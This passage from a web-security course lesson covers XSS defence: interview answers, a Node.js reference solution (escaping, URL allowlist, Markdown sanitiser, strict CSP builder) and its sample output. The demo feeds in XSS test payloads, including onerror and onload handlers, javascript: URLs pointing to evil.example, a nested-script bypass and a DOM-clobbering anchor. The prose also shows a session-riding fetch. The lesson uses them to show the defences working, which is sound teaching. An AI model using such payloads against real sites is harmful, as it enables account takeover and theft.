  <li><strong>Lessons from a real student production project (internal course bug log — not public CVEs):</strong> in one real student-run web system, a security review (<code>14/11/2026</code>, reproduced in a local MinIO lab with no observed production exploitation) found two presigned object-storage upload routes signing whatever <code>Content-Type</code> the client declared, allowing active <code>HTML/SVG/JS</code> files onto the shared media domain — a Stored XSS vector that no Markdown sanitiser can rescue unless upload paths also downgrade active types to <code>application/octet-stream</code> (covered in depth in <a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Lesson 6.2</a>). In the same project (<code>02/07/2026</code>), moving a third-party GIF API call from the browser (<code>NEXT_PUBLIC_*</code>) to a backend proxy (<code>/api/v1/gifs</code>) both hid the API key and kept browser <code>connect-src 'self'</code> tight. And an earlier bug (<code>15/11/2026</code>) where client and server enforced mismatched validation rules reminds us never to drift sanitisation policies between frontend and backend.</li>
  <li><strong>"What if…?" reality checks:</strong> <em>What if we just set <code>HttpOnly</code> on the session cookie and skip fixing XSS?</em> An attacker does not need to read <code>document.cookie</code> to take over an account — via <strong>Session Riding</strong>, injected JavaScript runs <code>fetch('/api/change-email', { method: 'POST', credentials: 'include' })</code> straight from the victim's browser, automatically attaching the <code>HttpOnly</code> cookie and reading any CSRF token right out of the DOM. <em>What if we flip Strict CSP straight into Enforce mode on Friday afternoon?</em> Inline analytics snippets or third-party payment widgets silently break for real users — which is why production teams always soak in <code>Content-Security-Policy-Report-Only</code> first.</li>
</ul>

<div class="pitfall co-tieu-de"><p><strong>Trap — Assuming "React + HttpOnly cookie" makes XSS harmless.</strong> React stops plain text interpolation inside JSX, and <code>HttpOnly</code> hides cookies from <code>document.cookie</code>, yet neither one blocks <code>href="javascript:..."</code>, unsanitised <code>dangerouslySetInnerHTML</code>, SSR JSON-LD breakout, or Session Riding against authenticated APIs. Defence in Depth requires all four Chapter 2 layers working together — and later pairing them with safe cookies (<a href="/courses/web-security/learn?lessonSlug=sec-4-2-phien">Lesson 4.2</a>) and CSRF protection (<a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Lesson 5.1</a>).</p></div>

<h4>How engineering teams do this at work</h4>
<p>In production Node.js/Next.js and Spring Boot teams, XSS defence is enforced by automated guardrails rather than developer memory: (1) ESLint rules such as <code>react/no-danger</code> and <code>no-script-url</code> plus Semgrep/CodeQL checks (<a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Lesson 10.2</a>) flag dangerous sinks in pull requests; (2) a single shared sanitisation module (<code>lib/sanitize.ts</code>) owns every <code>DOMPurify</code> / <code>sanitize-html</code> profile and is reviewed by <code>CODEOWNERS</code>; (3) Dependabot/Renovate (<a href="/courses/web-security/learn?lessonSlug=sec-8-3-dependabot">Lesson 8.3</a>) keeps sanitisers patched against new mXSS bypasses; (4) exactly one layer (middleware or reverse proxy, never both conflicting) emits a Strict CSP header after a 1–2 week <code>Report-Only</code> soak; and (5) automated security regression tests like <code>03-bo-test-cham-diem.mjs</code> run on every CI build.</p>

<h4>What interviewers will ask</h4>
<ol>
  <li><strong>"Our app uses parameterized SQL queries and React with HttpOnly cookies. Can it still suffer a full account takeover via XSS?"</strong><br><em>Strong answer:</em> Yes. Parameterized queries stop SQLi, not Stored XSS; React still has escape hatches (<code>dangerouslySetInnerHTML</code>, <code>href="javascript:"</code>, direct DOM refs, spread props, SSR JSON-LD breakout); and <code>HttpOnly</code> only hides cookies from <code>document.cookie</code> — injected JavaScript can still execute authenticated actions via Session Riding and read CSRF tokens from the DOM.</li>
  <li><strong>"Why do we render Markdown to HTML first and sanitise afterward — and why must we never run string replacements after sanitising?"</strong><br><em>Strong answer:</em> Sanitising raw Markdown misses pure Markdown XSS like <code>[click](javascript:...)</code> and corrupts Markdown syntax like <code>&gt;</code> blockquotes. Conversely, mutating HTML strings <em>after</em> sanitising breaks the parser's security guarantees and can re-assemble live tags or trigger Mutation XSS (mXSS) when the browser parses the result.</li>
  <li><strong>"Why is a nonce-based Strict CSP with <code>'strict-dynamic'</code> preferred over listing trusted CDN hostnames?"</strong><br><em>Strong answer:</em> Host allowlists are brittle and routinely bypassed via JSONP endpoints, script gadgets, or user-uploaded active files on allowed origins. A fresh 128-bit per-request nonce with <code>'strict-dynamic'</code>, <code>object-src 'none'</code>, and <code>base-uri 'none'</code> trusts scripts by cryptographic proof rather than domain name — and teams roll it out safely via <code>Content-Security-Policy-Report-Only</code> before enforcing.</li>
  <li><strong>"What is the difference between encoding and sanitising? When should you use each one?"</strong><br><em>Strong answer:</em> Use <strong>context-aware encoding</strong> whenever user input is plain text (comments, names, search queries) — every special character like <code>&lt;</code> is turned into inert text so zero HTML renders. Use <strong>allowlist sanitisation</strong> (<code>DOMPurify</code> / <code>sanitize-html</code> / OWASP Java HTML Sanitizer) only when the feature genuinely requires rendering a safe subset of HTML (such as Markdown or rich-text notes), parsing the markup and keeping only permitted tags, attributes, and safe URL protocols.</li>
  <li><strong>"What are Trusted Types, and how do they complement CSP?"</strong><br><em>Strong answer:</em> <strong>Trusted Types</strong> (enabled via <code>require-trusted-types-for 'script'</code> and <code>trusted-types &lt;policy-name&gt;</code>) lock down dangerous browser DOM XSS sinks like <code>innerHTML</code> so they reject raw strings at runtime and accept only typed objects produced by a named, audited policy (such as a policy wrapping <code>DOMPurify</code>). While CSP restricts which scripts can load or execute, Trusted Types block DOM XSS bugs before hostile HTML ever enters the DOM.</li>
</ol>

<h3>✅ Reference solution (read after you try)</h3>
<p>Compare your <code>my-fix.mjs</code> with the reference solution below. Pay special attention to the warning in Fix 3: <code>sanitizeHtmlAllowlist</code> is a zero-dependency educational parser built so this lab runs out of the box with pure Node.js — in any real production app, always replace that function with battle-tested <strong>DOMPurify</strong> (or <strong>sanitize-html</strong> on Express, or <strong>OWASP Java HTML Sanitizer</strong> on Spring Boot).</p>

<pre><code class="language-javascript"><span class="tok-comment">// Save as chay/sec-2-5-lab/02-loi-giai-va-chuan.mjs</span>
<span class="tok-comment">// Run: node chay/sec-2-5-lab/02-loi-giai-va-chuan.mjs</span>
<span class="tok-comment">// Lab 2 Reference Solution: Hardened "CampusNotes" (pure Node.js, LOCAL ONLY).</span>
<span class="tok-comment">// NOTE: The educational allowlist HTML sanitiser below is for zero-dependency learning;</span>
<span class="tok-comment">// in production Node.js / React / Next.js apps, ALWAYS use DOMPurify or sanitize-html.</span>
import crypto from 'node:crypto';
import path from 'node:path';
import { DatabaseSync } from 'node:sqlite';
import { fileURLToPath } from 'node:url';

<span class="tok-comment">// =========================================================================</span>
<span class="tok-comment">// FIX 1 (Lesson 2.1): Context-aware HTML encoding &amp; safe DOM text sink</span>
<span class="tok-comment">// =========================================================================</span>
export function escapeHtml(value) {
  return String(value ?? '')
    .replaceAll('&amp;', '&amp;amp;')
    .replaceAll('&lt;', '&amp;lt;')
    .replaceAll('&gt;', '&amp;gt;')
    .replaceAll('"', '&amp;quot;')
    .replaceAll("'", '&amp;#39;');
}

export function renderSearchAndCommentsSafe(conn, { rawQuery = '', rawHash = '' } = {}) {
  const rows = conn.prepare('SELECT id, author, body FROM comments ORDER BY id').all();
  const safeQuery = escapeHtml(rawQuery);
  const searchBanner = &#96;&lt;div class="banner"&gt;Results for: &#36;{safeQuery}&lt;/div&gt;&#96;;

  <span class="tok-comment">// Encode strictly at render time; keep raw original text in SQLite</span>
  const commentList = rows
    .map((r) =&gt; &#96;&lt;li&gt;&lt;strong&gt;&#36;{escapeHtml(r.author)}:&lt;/strong&gt; &#36;{escapeHtml(r.body)}&lt;/li&gt;&#96;)
    .join('&#92;n');

  <span class="tok-comment">// Simulated DOM text sink (Node.js has no browser DOM).</span>
  <span class="tok-comment">// In real browser code, write directly to: el.textContent = decodeURIComponent(location.hash.slice(1))</span>
  const rawFragment = rawHash.startsWith('#') ? rawHash.slice(1) : rawHash;
  let decodedNotice = rawFragment;
  try {
    decodedNotice = decodeURIComponent(rawFragment);
  } catch {
    decodedNotice = rawFragment;
  }
  const domNoticeTextNode = {
    sink: 'textContent',
    text: decodedNotice,
    renderedHtmlPreview: &#96;&lt;div id="notice"&gt;&#36;{escapeHtml(decodedNotice)}&lt;/div&gt;&#96;,
  };
  return { searchBanner, commentList, domNoticeTextNode };
}

<span class="tok-comment">// =========================================================================</span>
<span class="tok-comment">// FIX 2 (Lesson 2.2): URL Protocol Allowlist, Prop Allowlist, Safe SSR JSON-LD</span>
<span class="tok-comment">// =========================================================================</span>
const ALLOWED_PROTOCOLS = new Set(['http:', 'https:', 'mailto:']);
const ALLOWED_CARD_PROPS = new Set(['className', 'title', 'aria-label']);

export function safeHref(rawUrl) {
  if (typeof rawUrl !== 'string') return '#';
  <span class="tok-comment">// Follow WHATWG URL preprocessing: trim leading/trailing C0 controls &amp; space,</span>
  <span class="tok-comment">// and strip ASCII tab/LF/CR anywhere in the string.</span>
  const cleaned = rawUrl
    .replace(/^[&#92;u0000-&#92;u0020]+|[&#92;u0000-&#92;u0020]+$/g, '')
    .replace(/[&#92;u0009&#92;u000A&#92;u000D]/g, '');

  if (!cleaned) return '#';

  <span class="tok-comment">// Relative path allowlist: starts with single '/', blocking '//' and '/&#92;'</span>
  if (/^&#92;/(?![/&#92;&#92;])/.test(cleaned)) {
    return cleaned;
  }
  <span class="tok-comment">// Safe in-page fragment anchor</span>
  if (/^#[A-Za-z0-9_-]+$/.test(cleaned)) {
    return cleaned;
  }

  try {
    const parsed = new URL(cleaned);
    if (ALLOWED_PROTOCOLS.has(parsed.protocol)) {
      return parsed.href;
    }
  } catch {
    return '#';
  }
  return '#';
}

export function safeJsonLd(data) {
  return JSON.stringify(data)
    .replaceAll('&lt;', '&#92;&#92;u003c')
    .replaceAll('&gt;', '&#92;&#92;u003e')
    .replaceAll('&amp;', '&#92;&#92;u0026')
    .replaceAll('&#92;u2028', '&#92;&#92;u2028')
    .replaceAll('&#92;u2029', '&#92;&#92;u2029');
}

export function renderAuthorCardAndJsonLdSafe(author, extraProps = {}, seoData = {}) {
  const safeUrl = safeHref(author?.website);
  const safeName = escapeHtml(author?.name ?? 'Anonymous');

  <span class="tok-comment">// Strict prop allowlist (blocks dangerouslySetInnerHTML, on*, __proto__)</span>
  const safeAttrs = [];
  if (extraProps &amp;&amp; typeof extraProps === 'object' &amp;&amp; !Array.isArray(extraProps)) {
    for (const key of Object.keys(extraProps)) {
      if (!ALLOWED_CARD_PROPS.has(key)) continue;
      const val = extraProps[key];
      if (typeof val !== 'string') continue;
      const attrName = key === 'className' ? 'class' : key;
      safeAttrs.push(&#96;&#36;{attrName}="&#36;{escapeHtml(val)}"&#96;);
    }
  }

  const isExternal = safeUrl.startsWith('http://') || safeUrl.startsWith('https://');
  if (isExternal) {
    safeAttrs.push('target="_blank"');
    safeAttrs.push('rel="noopener noreferrer"');
  }

  const attrString = safeAttrs.length ? ' ' + safeAttrs.join(' ') : '';
  const linkHtml = &#96;&lt;a href="&#36;{escapeHtml(safeUrl)}"&#36;{attrString}&gt;&#36;{safeName}&lt;/a&gt;&#96;;
  const jsonLdTag = &#96;&lt;script type="application/ld+json"&gt;&#36;{safeJsonLd(seoData)}&lt;/script&gt;&#96;;
  return { safeUrl, linkHtml, jsonLdTag };
}

<span class="tok-comment">// =========================================================================</span>
<span class="tok-comment">// FIX 3 (Lesson 2.3): Render Markdown FIRST, then Allowlist-Sanitise (no post-mutation)</span>
<span class="tok-comment">// =========================================================================</span>
const ALLOWED_HTML_TAGS = new Set(['p', 'strong', 'em', 'code', 'ul', 'li', 'a', 'br']);
const VOID_TAGS = new Set(['br']);
const STRIP_WITH_CONTENT_TAGS = new Set(['script', 'style', 'iframe', 'svg', 'math', 'noscript', 'textarea']);

function sanitizeHtmlAllowlist(dirtyHtml) {
  <span class="tok-comment">// Educational token-based allowlist sanitiser (zero dependencies).</span>
  <span class="tok-comment">// Production rule: replace this function with DOMPurify or sanitize-html!</span>
  const tokenRe = /&lt;&#92;/?([a-zA-Z][a-zA-Z0-9-]*)(&#92;s[^&gt;]*?)?&#92;/?&gt;|[^&lt;]+|&lt;/g;
  const output = [];
  const openStack = [];
  let skipDepth = 0;
  let skipTag = null;

  for (const match of dirtyHtml.matchAll(tokenRe)) {
    const raw = match[0];
    const tagName = match[1]?.toLowerCase();
    const rawAttrs = match[2] ?? '';

    if (!tagName) {
      if (skipDepth === 0) {
        output.push(escapeHtml(raw));
      }
      continue;
    }

    const isClosing = raw.startsWith('&lt;/');

    if (skipDepth &gt; 0) {
      if (!isClosing &amp;&amp; tagName === skipTag) skipDepth++;
      else if (isClosing &amp;&amp; tagName === skipTag) {
        skipDepth--;
        if (skipDepth === 0) skipTag = null;
      }
      continue;
    }

    if (!isClosing &amp;&amp; STRIP_WITH_CONTENT_TAGS.has(tagName)) {
      skipTag = tagName;
      skipDepth = 1;
      continue;
    }

    if (!ALLOWED_HTML_TAGS.has(tagName)) {
      <span class="tok-comment">// Drop disallowed tags (img, details, iframe, form, etc.)</span>
      continue;
    }

    if (isClosing) {
      const idx = openStack.lastIndexOf(tagName);
      if (idx !== -1) {
        while (openStack.length &gt; idx) {
          output.push(&#96;&lt;/&#36;{openStack.pop()}&gt;&#96;);
        }
      }
      continue;
    }

    if (VOID_TAGS.has(tagName)) {
      output.push(&#96;&lt;&#36;{tagName}&gt;&#96;);
      continue;
    }

    if (tagName === 'a') {
      <span class="tok-comment">// Allow ONLY href (validated via safeHref); strip id, name, style, on* (stops DOM Clobbering &amp; XSS)</span>
      const hrefMatch = rawAttrs.match(/&#92;bhref&#92;s*=&#92;s*(?:"([^"]*)"|'([^']*)'|([^&#92;s"'=&lt;&gt;&#96;]+))/i);
      const candidateHref = hrefMatch ? (hrefMatch[1] ?? hrefMatch[2] ?? hrefMatch[3] ?? '') : '';
      const cleanHref = safeHref(candidateHref);
      output.push(&#96;&lt;a href="&#36;{escapeHtml(cleanHref)}" rel="noopener noreferrer ugc nofollow"&gt;&#96;);
      openStack.push('a');
    } else {
      <span class="tok-comment">// Formatting tags get zero attributes (strips onclick, id, name, style)</span>
      output.push(&#96;&lt;&#36;{tagName}&gt;&#96;);
      openStack.push(tagName);
    }
  }

  while (openStack.length &gt; 0) {
    output.push(&#96;&lt;/&#36;{openStack.pop()}&gt;&#96;);
  }
  return output.join('');
}

export function renderMarkdownNoteSafe(rawMarkdown) {
  if (typeof rawMarkdown !== 'string') return '';
  <span class="tok-comment">// Step 1: Convert a small subset of Markdown to HTML FIRST</span>
  let rendered = rawMarkdown
    .replace(/&#96;([^&#96;]+)&#96;/g, '&lt;code&gt;$1&lt;/code&gt;')
    .replace(/&#92;*&#92;*([^*]+)&#92;*&#92;*/g, '&lt;strong&gt;$1&lt;/strong&gt;')
    .replace(/&#92;*([^*]+)&#92;*/g, '&lt;em&gt;$1&lt;/em&gt;')
    .replace(/&#92;[([^&#92;]]+)&#92;]&#92;(([^)]+)&#92;)/g, '&lt;a href="$2"&gt;$1&lt;/a&gt;');

  <span class="tok-comment">// Step 2: Sanitise the resulting HTML with an allowlist</span>
  <span class="tok-comment">// Step 3: Return immediately — NEVER mutate HTML string after sanitisation!</span>
  return sanitizeHtmlAllowlist(rendered);
}

<span class="tok-comment">// =========================================================================</span>
<span class="tok-comment">// FIX 4 (Lesson 2.4): Strict CSP (Nonce + 'strict-dynamic' + Report-Only + Report Sanitiser)</span>
<span class="tok-comment">// =========================================================================</span>
export function generateCspNonce() {
  return crypto.randomBytes(16).toString('base64');
}

export function createStrictCsp({
  nonce = generateCspNonce(),
  reportOnly = false,
  reportEndpoint = '/api/csp-report',
  trustedTypesPolicy = 'dompurify-policy',
} = {}) {
  const directives = [
    "default-src 'none'",
    &#96;script-src 'nonce-&#36;{nonce}' 'strict-dynamic'&#96;,
    &#96;style-src 'self' 'nonce-&#36;{nonce}'&#96;,
    "img-src 'self' https:",
    "font-src 'self'",
    "connect-src 'self'",
    "object-src 'none'",
    "base-uri 'none'",
    "form-action 'self'",
    "frame-ancestors 'none'",
  ];

  if (trustedTypesPolicy) {
    directives.push("require-trusted-types-for 'script'");
    directives.push(&#96;trusted-types &#36;{trustedTypesPolicy}&#96;);
  }
  if (reportEndpoint) {
    <span class="tok-comment">// report-uri works across browsers but is deprecated in CSP3; in production also emit report-to + Reporting-Endpoints</span>
    directives.push(&#96;report-uri &#36;{reportEndpoint}&#96;);
  }

  return {
    headerName: reportOnly ? 'Content-Security-Policy-Report-Only' : 'Content-Security-Policy',
    headerValue: directives.join('; '),
    nonce,
  };
}

function parseCspDirectives(cspHeader) {
  const map = new Map();
  for (const part of cspHeader.split(';')) {
    const tokens = part.trim().split(/&#92;s+/).filter(Boolean);
    if (tokens.length &gt; 0) {
      map.set(tokens[0].toLowerCase(), tokens.slice(1));
    }
  }
  return map;
}

export function evaluateCspAttempt(cspHeader, attempt) {
  const dirs = parseCspDirectives(cspHeader);
  const scriptSrc = dirs.get('script-src') ?? dirs.get('default-src') ?? [];
  const connectSrc = dirs.get('connect-src') ?? dirs.get('default-src') ?? [];
  const baseUri = dirs.get('base-uri') ?? [];
  const objectSrc = dirs.get('object-src') ?? dirs.get('default-src') ?? [];

  const hasStrictDynamic = scriptSrc.includes("'strict-dynamic'");
  const hasNonceOrHash = scriptSrc.some((t) =&gt; t.startsWith("'nonce-") || t.startsWith("'sha"));

  if (attempt.kind === 'inline-script') {
    if (attempt.nonce &amp;&amp; scriptSrc.includes(&#96;'nonce-&#36;{attempt.nonce}'&#96;)) {
      return { allowed: true, reason: 'ALLOWED: valid per-request nonce matched' };
    }
    if (!hasNonceOrHash &amp;&amp; scriptSrc.includes("'unsafe-inline'")) {
      return { allowed: true, reason: "ALLOWED: 'unsafe-inline' without nonce/hash" };
    }
    return { allowed: false, reason: 'BLOCKED: inline script missing valid nonce' };
  }

  if (attempt.kind === 'external-script') {
    if (attempt.nonce &amp;&amp; scriptSrc.includes(&#96;'nonce-&#36;{attempt.nonce}'&#96;)) {
      return { allowed: true, reason: 'ALLOWED: external script carries valid nonce' };
    }
    if (attempt.createdByTrustedScript &amp;&amp; hasStrictDynamic) {
      return { allowed: true, reason: "ALLOWED: propagated dynamically via 'strict-dynamic'" };
    }
    if (hasStrictDynamic) {
      return { allowed: false, reason: "BLOCKED: 'strict-dynamic' ignores host allowlists for parser-inserted scripts" };
    }
    if (attempt.origin &amp;&amp; scriptSrc.includes(attempt.origin)) {
      return { allowed: true, reason: &#96;ALLOWED: origin &#36;{attempt.origin} in host allowlist&#96; };
    }
    return { allowed: false, reason: 'BLOCKED: external script not authorised by script-src' };
  }

  if (attempt.kind === 'base-tag') {
    if (baseUri.includes("'none'")) {
      return { allowed: false, reason: "BLOCKED: base-uri 'none' stops &lt;base&gt; hijacking" };
    }
    return { allowed: true, reason: 'ALLOWED: base-uri not restricted' };
  }

  if (attempt.kind === 'object') {
    if (objectSrc.includes("'none'")) {
      return { allowed: false, reason: "BLOCKED: object-src 'none' blocks plugin objects" };
    }
    return { allowed: true, reason: 'ALLOWED: object-src not restricted' };
  }

  if (attempt.kind === 'connect') {
    if (connectSrc.includes("'self'") &amp;&amp; attempt.sameOrigin) {
      return { allowed: true, reason: "ALLOWED: same-origin fetch matches connect-src 'self'" };
    }
    if (attempt.origin &amp;&amp; connectSrc.includes(attempt.origin)) {
      return { allowed: true, reason: &#96;ALLOWED: origin &#36;{attempt.origin} in connect-src&#96; };
    }
    return { allowed: false, reason: &#96;BLOCKED: connect-src denies exfiltration to &#36;{attempt.origin ?? 'unknown'}&#96; };
  }

  return { allowed: false, reason: 'BLOCKED: unknown attempt kind' };
}

const NOISE_PREFIXES = ['chrome-extension:', 'moz-extension:', 'safari-extension:', 'about:'];

export function sanitizeCspReport(rawPayload) {
  const report = rawPayload?.['csp-report'] ?? rawPayload;
  if (!report || typeof report !== 'object') return null;

  const blockedUri = String(report['blocked-uri'] ?? report.blockedURL ?? '');
  const sourceFile = String(report['source-file'] ?? report.sourceFile ?? '');
  if (
    NOISE_PREFIXES.some((p) =&gt; blockedUri.startsWith(p) || sourceFile.startsWith(p))
  ) {
    return null; <span class="tok-comment">// Drop browser-extension noise</span>
  }

  const stripQueryAndHash = (rawUrl) =&gt; {
    try {
      const u = new URL(String(rawUrl));
      return &#96;&#36;{u.origin}&#36;{u.pathname}&#96;;
    } catch {
      return String(rawUrl).split(/[?#]/)[0];
    }
  };

  return {
    documentUri: stripQueryAndHash(report['document-uri'] ?? report.documentURL ?? ''),
    violatedDirective: String(report['violated-directive'] ?? report.effectiveDirective ?? ''),
    blockedUri: stripQueryAndHash(blockedUri),
    scriptSample: String(report['script-sample'] ?? report.sample ?? '').slice(0, 40),
  };
}

<span class="tok-comment">// =========================================================================</span>
<span class="tok-comment">// Self-run verification demo (skipped when imported by 03-bo-test-cham-diem.mjs)</span>
<span class="tok-comment">// =========================================================================</span>
if (process.argv[1] &amp;&amp; path.resolve(process.argv[1]) === fileURLToPath(import.meta.url)) {
  const db = new DatabaseSync(':memory:');
  db.exec('CREATE TABLE comments (id INTEGER PRIMARY KEY AUTOINCREMENT, author TEXT, body TEXT);');
  const ins = db.prepare('INSERT INTO comments (author, body) VALUES (?, ?)');
  ins.run('minh_se', 'Great summary of HTTP headers!');
  ins.run('attacker_01', 'Check &lt;img src=x onerror="alert(1)"&gt;');

  try {
    console.log('=== [1] SAFE RENDERING (Stored + Reflected + DOM text sink) ===');
    const safe1 = renderSearchAndCommentsSafe(db, {
      rawQuery: '"&gt;&lt;svg onload=alert("REFLECTED")&gt;',
      rawHash: '#%3Cimg%20src=x%20onerror=alert(%22DOM_XSS%22)%3E',
    });
    console.log('Banner:', safe1.searchBanner);
    console.log('Comments:&#92;n' + safe1.commentList);
    console.log('DOM sink:', safe1.domNoticeTextNode.sink, '=&gt;', safe1.domNoticeTextNode.renderedHtmlPreview);

    console.log('&#92;n=== [2] SAFE REACT / NEXT.JS HELPERS ===');
    const safe2 = renderAuthorCardAndJsonLdSafe(
      { name: 'An Nguyen', website: ' &#92;tJaVaScRiPt:alert("HREF_XSS")' },
      { className: 'author-link', onClick: 'steal()', dangerouslySetInnerHTML: { __html: 'bad' } },
      { title: 'Week 2 Notes', author: '&lt;/script&gt;&lt;img src=x onerror=alert(1)&gt;' }
    );
    console.log('Link HTML:', safe2.linkHtml);
    console.log('JSON-LD:', safe2.jsonLdTag);

    console.log('&#92;n=== [3] SAFE MARKDOWN -&gt; ALLOWLIST SANITISE ===');
    const mdSample = [
      '**Summary** &lt;scr&lt;script&gt;&lt;/script&gt;ipt&gt;alert("NESTED_BYPASS")&lt;/scr&lt;script&gt;&lt;/script&gt;ipt&gt;',
      '&lt;details open ontoggle=alert(1)&gt;Click&lt;/details&gt;',
      '[Bad](javascript:document.location="https://evil.example/phish") &amp; [Docs](https://owasp.org/)',
      '&lt;a id="APP_CONFIG" href=&quot;https://evil.example/api&quot;&gt;clobber&lt;/a&gt;',
    ].join(' | ');
    console.log(renderMarkdownNoteSafe(mdSample));

    console.log('&#92;n=== [4] STRICT CSP + REPORT SANITISER ===');
    const csp = createStrictCsp({ reportOnly: false });
    console.log('Header:', csp.headerName);
    console.log('Nonce length (base64 chars):', csp.nonce.length);
    console.log('Policy:', csp.headerValue.replaceAll(csp.nonce, '&lt;NONCE&gt;'));
    console.log('Inline without nonce =&gt;', evaluateCspAttempt(csp.headerValue, { kind: 'inline-script' }).reason);
    console.log('Inline with valid nonce =&gt;', evaluateCspAttempt(csp.headerValue, { kind: 'inline-script', nonce: csp.nonce }).reason);
    console.log('Exfil to baways.example =&gt;', evaluateCspAttempt(csp.headerValue, { kind: 'connect', origin: 'https://baways.example', sameOrigin: false }).reason);
    console.log(
      'Sanitized CSP report:',
      sanitizeCspReport({
        'csp-report': {
          'document-uri': 'https://campusnotes.local/reset?token=secret_reset_991',
          'violated-directive': 'script-src',
          'blocked-uri': 'inline',
          'script-sample': 'alert(1)',
        },
      })
    );
  } finally {
    db.close();
  }
}</code></pre>

<div class="out">=== [1] SAFE RENDERING (Stored + Reflected + DOM text sink) ===
Banner: &lt;div class="banner"&gt;Results for: &amp;quot;&amp;gt;&amp;lt;svg onload=alert(&amp;quot;REFLECTED&amp;quot;)&amp;gt;&lt;/div&gt;
Comments:
&lt;li&gt;&lt;strong&gt;minh_se:&lt;/strong&gt; Great summary of HTTP headers!&lt;/li&gt;
&lt;li&gt;&lt;strong&gt;attacker_01:&lt;/strong&gt; Check &amp;lt;img src=x onerror=&amp;quot;alert(1)&amp;quot;&amp;gt;&lt;/li&gt;
DOM sink: textContent =&gt; &lt;div id="notice"&gt;&amp;lt;img src=x onerror=alert(&amp;quot;DOM_XSS&amp;quot;)&amp;gt;&lt;/div&gt;

=== [2] SAFE REACT / NEXT.JS HELPERS ===
Link HTML: &lt;a href="#" class="author-link"&gt;An Nguyen&lt;/a&gt;
JSON-LD: &lt;script type="application/ld+json"&gt;{"title":"Week 2 Notes","author":"&#92;u003c/script&#92;u003e&#92;u003cimg src=x onerror=alert(1)&#92;u003e"}&lt;/script&gt;

=== [3] SAFE MARKDOWN -&gt; ALLOWLIST SANITISE ===
&lt;strong&gt;Summary&lt;/strong&gt; &amp;lt;script&amp;gt;alert(&amp;quot;NESTED_BYPASS&amp;quot;)&amp;lt;/script&amp;gt; | Click | &lt;a href="#" rel="noopener noreferrer ugc nofollow"&gt;Bad&lt;/a&gt; &amp;amp; &lt;a href="https://owasp.org/" rel="noopener noreferrer ugc nofollow"&gt;Docs&lt;/a&gt; | &lt;a href=&quot;https://evil.example/api&quot; rel="noopener noreferrer ugc nofollow"&gt;clobber&lt;/a&gt;

=== [4] STRICT CSP + REPORT SANITISER ===
Header: Content-Security-Policy
Nonce length (base64 chars): 24
Policy: default-src 'none'; script-src 'nonce-&lt;NONCE&gt;' 'strict-dynamic'; style-src 'self' 'nonce-&lt;NONCE&gt;'; img-src 'self' https:; font-src 'self'; connect-src 'self'; object-src 'none'; base-uri 'none'; form-action 'self'; frame-ancestors 'none'; require-trusted-types-for 'script'; trusted-types dompurify-policy; report-uri /api/csp-report
Inline without nonce =&gt; BLOCKED: inline script missing valid nonce
Inline with valid nonce =&gt; ALLOWED: valid per-request nonce matched
Exfil to baways.example =&gt; BLOCKED: connect-src denies exfiltration to https://baways.example
Sanitized CSP report: {
  documentUri: 'https://campusnotes.local/reset',
  violatedDirective: 'script-src',
  blockedUri: 'inline',
  scriptSample: 'alert(1)'
}</div>

<h4>Walking through output <code>[3]</code>: why <code>&lt;scr&lt;script&gt;&lt;/script&gt;ipt&gt;</code> becomes harmless escaped text</h4>
<p>In the vulnerable starter, deleting <code>&lt;script&gt;&lt;/script&gt;</code> in place glued <code>&lt;scr</code> and <code>ipt&gt;</code> back into a live tag. Watch what <code>sanitizeHtmlAllowlist</code> does token by token on <code>&lt;scr&lt;script&gt;&lt;/script&gt;ipt&gt;alert("NESTED_BYPASS")&lt;/scr&lt;script&gt;&lt;/script&gt;ipt&gt;</code>:</p>
<table>
  <thead>
    <tr><th>Step</th><th>Token read</th><th>Branch executed</th><th><code>skipDepth</code></th><th>Pushed to <code>output</code></th></tr>
  </thead>
  <tbody>
    <tr><td>1</td><td><code>&lt;</code></td><td>Not a valid tag (no <code>&gt;</code> before next <code>&lt;</code>) → <code>!tagName</code></td><td><code>0</code></td><td><code>&amp;lt;</code></td></tr>
    <tr><td>2</td><td><code>scr</code></td><td>Plain text → <code>!tagName</code></td><td><code>0</code></td><td><code>scr</code></td></tr>
    <tr><td>3</td><td><code>&lt;script&gt;</code></td><td><code>STRIP_WITH_CONTENT_TAGS.has('script')</code></td><td><code>0 → 1</code></td><td><em>(dropped)</em></td></tr>
    <tr><td>4</td><td><code>&lt;/script&gt;</code></td><td>Closing <code>skipTag</code> (<code>skipDepth &gt; 0</code>)</td><td><code>1 → 0</code></td><td><em>(dropped)</em></td></tr>
    <tr><td>5</td><td><code>ipt&gt;alert("NESTED_BYPASS")</code></td><td>Plain text → <code>escapeHtml(raw)</code></td><td><code>0</code></td><td><code>ipt&amp;gt;alert(&amp;quot;NESTED_BYPASS&amp;quot;)</code></td></tr>
    <tr><td>6</td><td><code>&lt;</code>, <code>/scr</code>, <code>&lt;script&gt;&lt;/script&gt;</code>, <code>ipt&gt;</code></td><td>Same sequence for the closing half</td><td><code>0 → 1 → 0</code></td><td><code>&amp;lt;/script&amp;gt;</code></td></tr>
  </tbody>
</table>
<p>Because the output is rebuilt from scratch from tokenized plain text and allowlisted tags, it never emits raw attacker markup — the pieces <code>&amp;lt;scr</code> and <code>ipt&amp;gt;</code> join only as literal escaped text (<code>&amp;lt;script&amp;gt;…&amp;lt;/script&amp;gt;</code>), never an executable <code>&lt;script&gt;</code> element.</p>

<h4>Understanding <code>'strict-dynamic'</code> and <code>report-uri</code> in output <code>[4]</code></h4>
<p>When paired with a per-request nonce (or hash), <code>'strict-dynamic'</code> does two crucial things that interviewers frequently ask about: first, it tells CSP3 browsers to <strong>ignore <code>'self'</code> and host allowlists</strong> for parser-inserted scripts, shutting down JSONP host bypasses; second, it <strong>propagates trust dynamically</strong> to any child script created at runtime (for example via <code>document.createElement('script')</code>) by an already-trusted nonced script — which is exactly what the <code>createdByTrustedScript</code> branch in <code>evaluateCspAttempt</code> models. Because older browsers do not understand <code>'strict-dynamic'</code>, production policies often append fallbacks such as <code>'unsafe-inline' https:</code> inside <code>script-src</code>, which modern CSP3 browsers automatically ignore whenever a nonce and <code>'strict-dynamic'</code> are present. Finally, while <code>report-uri /api/csp-report</code> still works across all browsers today, it is <strong>deprecated</strong> in CSP3; in production, pair it with <code>report-to csp-endpoint</code> and a matching <code>Reporting-Endpoints</code> HTTP response header.</p>

<h4>Automated 10-point grader (<code>03-bo-test-cham-diem.mjs</code>)</h4>
